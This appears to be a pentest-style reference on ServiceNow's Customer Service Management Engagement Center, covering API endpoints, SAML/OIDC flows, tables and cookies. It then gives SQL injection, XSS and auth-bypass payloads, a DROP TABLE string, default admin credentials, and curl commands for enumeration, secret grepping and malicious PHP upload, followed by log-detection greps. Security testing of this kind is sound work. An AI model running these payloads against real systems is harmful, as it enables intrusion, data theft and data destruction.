# ServiceNow Patterns and Findings Documentation

## Overview
This document consolidates the patterns, endpoints, authentication mechanisms, and security considerations discovered during the reverse engineering analysis of ServiceNow applications, particularly the Customer Service Management (CSM) Engagement Center.

## Table of Contents
1. [API Patterns](#api-patterns)
2. [Authentication Mechanisms](#authentication-mechanisms)
3. [Table Patterns](#table-patterns)
4. [Configuration Patterns](#configuration-patterns)
5. [Security Patterns](#security-patterns)
6. [Common Vulnerabilities](#common-vulnerabilities)
7. [Recommended Security Tests](#recommended-security-tests)

## API Patterns

### 1. Standard ServiceNow API Structure

#### REST Table API
```
Pattern: /api/now/table/{table_name}
Examples:
- /api/now/table/incident
- /api/now/table/sys_user
- /api/now/table/sn_customerservice_case
```

#### Engagement Center APIs (Discovered)
```
Pattern: /api/sn_csm_ec/engagement_center_api/{endpoint}
Examples:
- /api/sn_csm_ec/engagement_center_api/modules/{CONFIG_ID}
- /api/sn_csm_ec/engagement_center_api/checkUserRoles
```

#### Legacy APIs
```
- /xmlapi
- /JSONv2
```

### 2. Parameter Conventions

#### System Parameters (sysparm_*)
```javascript
var systemParameters = {
    // Query and filtering
    'sysparm_query': 'Encoded query string',
    'sysparm_fields': 'Comma-separated field list',
    'sysparm_limit': 'Record limit',
    'sysparm_offset': 'Record offset',
    
    // Context parameters (from code analysis)
    'sysparm_case_sys_id': 'Case system ID',
    'sysparm_default_topic': 'Default chat topic',
    'sysparm_requester_session_language': 'Session language',
    'sysparm_goto_url': 'Redirect URL after action',
    'sysparm_article': 'Knowledge base article reference',
    
    // Special parameters
    'sysparm_ck': 'Security check token'
};
```

#### Context Parameters
```javascript
var contextParameters = {
    'context_load': 'Context loading flag',
    'spa': 'Single page application flag',
    'called_proactively': 'Proactive help trigger flag',
    'called_onload': 'Called on page load flag',
    'recommendationsFromAnimation': 'From animation trigger'
};
```

### 3. HTTP Methods and Usage

#### Standard Operations
- `GET` - Retrieve records
- `POST` - Create records
- `PUT` - Update records
- `PATCH` - Partial update
- `DELETE` - Delete records

#### Custom Operations (Discovered)
- Portal navigation through iframe postMessage
- SAML/OIDC authentication flows
- Real-time chat integration

## Authentication Mechanisms

### 1. SAML Authentication Flow

```javascript
// Authentication trigger pattern
function authenticateViaSAML() {
    var popupFeature = "toolbar=no, location=no, directories=no, status=no, menubar=no, scrollbars=no, resizable=no, copyhistory=no, width=100, height=100";
    popupObjectReference = window.open(
        EC_ORIGIN + '/sn_csm_ec_saml_auth_landing_page.do', 
        "login", 
        popupFeature
    );
}

// Endpoints discovered:
// - /sn_csm_ec_saml_auth_landing_page.do
// - /login.do
// - /logout.do
```

### 2. OIDC Authentication Flow

```javascript
// Token-based authentication
function authenticateViaOIDC() {
    fetchTokenCallback().then(function(token) {
        if (token) {
            ID_TOKEN = token;
            // Form submission with hidden token field
            triggerOIDCLogin(ID_TOKEN);
        }
    });
}

// Token handling
function triggerOIDCLogin(token) {
    var hiddenInput = document.createElement("input");
    hiddenInput.type = "hidden";
    hiddenInput.name = "X_USER_TOKEN";
    hiddenInput.value = token;
    // ... form submission logic
}

// Endpoints discovered:
// - /sn_csm_ec_oidc_intermediate_login_page.do
// - /navpage.do?redirect_uri=/sn_csm_ec_oidc_intermediate_login_page.do
```

### 3. Session Management

```javascript
// Session storage patterns
var sessionStorageKeys = {
    'ec.launcher_last_status': 'Widget open/closed state',
    'ec.last_nav_data': 'Last navigation data'
};

// Cookie patterns
var cookiePatterns = [
    'JSESSIONID',           // Standard Java session
    'glide_session_store',  // ServiceNow session
    'glide_user_route',     // User routing
    'BIGipServer*',         // Load balancer
    'sysparm_ck'           // CSRF protection
];
```

## Table Patterns

### 1. Core ServiceNow Tables

#### ITSM Tables
```
incident             - Incident records
change_request       - Change requests
problem             - Problem records
task                - Generic task table
```

#### User Management
```
sys_user            - User accounts
sys_user_group      - User groups
sys_user_role       - User roles
sys_user_grmember   - Group memberships
```

#### System Tables
```
sys_dictionary      - Table/field definitions
sys_db_object       - Table definitions
sys_choice          - Choice lists
sys_properties      - System properties
```

### 2. Customer Service Management Tables (Discovered)

```javascript
var csmTables = {
    'sn_customerservice_case': 'Customer service cases',
    'wm_order': 'Work orders', 
    'wu_appointment': 'Walk-up appointments'
};

// System IDs discovered
var catalogItemIds = {
    'customer_case': '5fc3f6141d756410f877631e17be4ece',
    'employee_case': '097aa7701d7da410f877631e17be4ede',
    'technician_appointment': '19b5cede07642010f55596fe0ad3003c'
};
```

### 3. Table Naming Conventions

```javascript
var namingPatterns = {
    'sys_*': 'System tables',
    'sn_*': 'ServiceNow application tables',
    'x_*': 'Custom scoped application tables',
    'u_*': 'Custom global tables',
    'sc_*': 'Service Catalog tables',
    'kb_*': 'Knowledge Base tables',
    'cmdb_*': 'Configuration Management Database tables'
};
```

## Configuration Patterns

### 1. Feature Context Mapping

```javascript
var CONTEXT_FEATURE_MAP = {
    "CHAT": {
        static: {
            "id": "em_chat",
            "context_load": "chat"
        },
        params: {
            "case_id": "sysparm_case_sys_id",
            "topic_id": "sysparm_default_topic",
            "language": "sysparm_requester_session_language"
        }
    },
    "CASE": {
        static: { "id": "ec_case_details" },
        params: { "table": "table", "sys_id": "sys_id" }
    },
    "WORK_ORDER": {
        static: { "id": "em_task_details" },
        params: { "table": "table", "sys_id": "sys_id" }
    },
    "NEW_CASE": {
        static: {
            "id": "sc_cat_item",
            "sys_id": NEW_CASE_CAT_ITEM_SYS_ID
        },
        params: {}
    },
    "SEARCH": {
        static: {
            "id": "search",
            "spa": "1"
        },
        params: { "q": "q" }
    }
};
```

### 2. UI Configuration

```javascript
var uiConfig = {
    // Widget dimensions
    iframe_height: "700px",
    iframe_docout_width: "420px",
    iframe_docin_width: "400px",
    floating_bubble_size: "60",
    
    // Positioning
    v_padding: "10",
    h_padding: "50",
    messenger_location: "right",
    
    // Styling
    icon_color: "#4F52BE",
    notification_bg_color: "#B5DDE5",
    notification_text_color: "#000000"
};
```

### 3. Message Types (Cross-Origin Communication)

```javascript
var messageTypes = [
    // Synchronization
    'SYC',                          // Sync request
    'SYC_ACK!',                     // Sync acknowledgment
    
    // Widget control
    'OPEN_MESSENGER',               // Open widget
    'CLOSE_MESSENGER',              // Close widget
    'IFRAME_DOC_OUT',               // Dock out
    'IFRAME_DOC_IN',                // Dock in
    
    // Authentication
    'LOGIN_EVENT',                  // User login
    'USER_STATE_CHANGE',            // User state change
    'GLIDE_REFRESH',                // Session refresh
    
    // Navigation
    'UPDATE_LAST_NAV',              // Update navigation
    'LOCATION_CHANGED',             // Location change
    
    // Notifications
    'SHOW_NOTIFICATION',            // Show popup
    'UPDATE_NOTIFICATION_COUNT',     // Update badge
    
    // Proactive help
    'OPEN_PROACTIVE_WIDGET',        // Proactive help trigger
    'CLOSE_PROACTIVE_HELP',         // Close proactive help
    'OPEN_PROACTIVE_OR_RECOMMENDATIONS' // Open recommendations
];
```

## Security Patterns

### 1. Cross-Origin Communication Security

```javascript
// Origin validation pattern
window.addEventListener("message", function(e) {
    if (e.origin !== EC_ORIGIN)
        return;
    
    // Process message...
});

// Security considerations:
// - Origin validation is present
// - Message type validation
// - Potential for message injection if origin is compromised
```

### 2. Token Handling

```javascript
// Client-side token storage (potential risk)
var ID_TOKEN = "";              // Stored in global variable
var CONFIG_ID = "";             // Configuration identifier

// OIDC token submission
hiddenInput.name = "X_USER_TOKEN";
hiddenInput.value = token;

// Security concerns:
// - Tokens stored in JavaScript variables
// - Potential exposure through dev tools
// - No token encryption visible
```

### 3. Session Storage Usage

```javascript
// Local storage patterns
sessionStorage.setItem("ec.launcher_last_status", "opened");
localStorage.setItem("ec.last_nav_data", JSON.stringify(data));

// Security considerations:
// - Sensitive navigation data in localStorage
// - No encryption of stored data
// - Persistent across sessions
```

## Common Vulnerabilities

### 1. Information Disclosure Vulnerabilities

#### High-Risk Endpoints
```
/api/now/table/sys_user          - User information
/api/now/table/sys_properties    - System configuration
/api/now/table/sys_dictionary    - Database schema
/stats.do                        - System statistics
```

#### Medium-Risk Endpoints
```
/api/now/table/sys_user_role     - User roles
/api/sn_csm_ec/engagement_center_api/checkUserRoles - Role information
/cache.do                        - Cache information
```

### 2. Injection Vulnerabilities

#### SQL Injection Targets
```javascript
// Common vulnerable parameters
var sqlInjectionTargets = [
    'sysparm_query',
    'sysparm_fields', 
    'q',
    'search'
];

// Example payloads
var sqlPayloads = [
    "' OR '1'='1",
    "' UNION SELECT 1,2,3--",
    "'; DROP TABLE test;--"
];
```

#### XSS Vulnerabilities
```javascript
// XSS injection points
var xssTargets = [
    'Query parameters reflected in responses',
    'Error messages',
    'Search functionality',
    'User input fields'
];

// Example payloads
var xssPayloads = [
    "<script>alert('XSS')</script>",
    "javascript:alert(1)",
    "<img src=x onerror=alert(1)>"
];
```

### 3. Authentication Bypass

#### Common Attack Vectors
```javascript
// SQL injection in authentication
var authBypassPayloads = [
    "admin'--",
    "' OR '1'='1'--",
    "admin' OR 1=1--"
];

// Default credentials
var defaultCredentials = [
    {username: "admin", password: "admin"},
    {username: "admin", password: ""},
    {username: "system", password: "system"}
];
```

### 4. Access Control Issues

#### Direct Object Reference
```javascript
// Vulnerable patterns
var dorEndpoints = [
    '/api/now/table/sys_user/admin',
    '/api/now/table/incident/1',
    '/api/now/table/change_request/2'
];

// Enumeration attacks
var enumerationEndpoints = [
    '/api/now/table/sys_user?sysparm_limit=1000',
    '/api/now/table/incident?sysparm_limit=1000'
];
```

## Recommended Security Tests

### 1. Information Disclosure Testing

```bash
# Test system information disclosure
curl -s "https://target.service-now.com/api/now/table/sys_properties" | grep -i "password\|secret\|token"

# Test user enumeration
curl -s "https://target.service-now.com/api/now/table/sys_user?sysparm_limit=10"

# Test schema disclosure
curl -s "https://target.service-now.com/api/now/table/sys_dictionary?sysparm_limit=10"
```

### 2. Injection Testing

```bash
# SQL injection testing
curl -s "https://target.service-now.com/api/now/table/incident?sysparm_query=' OR '1'='1"

# XSS testing
curl -s "https://target.service-now.com/api/now/table/incident?q=<script>alert(1)</script>"

# Template injection testing
curl -s "https://target.service-now.com/api/now/table/incident?sysparm_query=\${7*7}"
```

### 3. Authentication Testing

```bash
# Test default credentials
curl -X POST "https://target.service-now.com/login.do" \
  -d "user_name=admin&user_password=admin"

# Test SQL injection in auth
curl -X POST "https://target.service-now.com/login.do" \
  -d "user_name=admin'--&user_password=anything"
```

### 4. Access Control Testing

```bash
# Test direct object references
curl -s "https://target.service-now.com/api/now/table/sys_user/admin"

# Test privilege escalation
curl -s "https://target.service-now.com/api/now/table/sys_user_role" \
  -H "Authorization: Bearer [low_privilege_token]"
```

### 5. File Upload Testing

```bash
# Test malicious file upload
curl -X POST "https://target.service-now.com/api/now/attachment/file" \
  -F "file=@malicious.php;type=application/x-php"
```

## Detection and Monitoring

### 1. Log Analysis Patterns

```bash
# Look for injection attempts
grep -i "union\|select\|drop\|insert\|update" /var/log/servicenow/access.log

# Look for authentication anomalies
grep -i "login\|authentication\|failed" /var/log/servicenow/security.log

# Look for privilege escalation
grep -i "role\|privilege\|admin" /var/log/servicenow/audit.log
```

### 2. Network Monitoring

```bash
# Monitor for data exfiltration
tcpdump -i any -w capture.pcap host [servicenow-instance]

# Look for unusual API usage
grep -E "/api/now/table/(sys_user|sys_properties|sys_dictionary)" /var/log/nginx/access.log
```

## Conclusion

This documentation provides a comprehensive overview of ServiceNow patterns discovered through reverse engineering analysis. The findings highlight several key areas of security concern:

1. **Extensive API surface** with potential for information disclosure
2. **Multiple authentication mechanisms** with varying security levels
3. **Client-side token handling** that may expose sensitive data
4. **Cross-origin communication** requiring careful validation
5. **Standard web application vulnerabilities** applicable to ServiceNow

Security practitioners should focus testing efforts on:
- API endpoint enumeration and access control testing
- Injection vulnerability testing across all input parameters
- Authentication and session management testing
- Information disclosure through various endpoints
- Cross-origin communication security

Always ensure proper authorization before conducting any security testing on ServiceNow instances.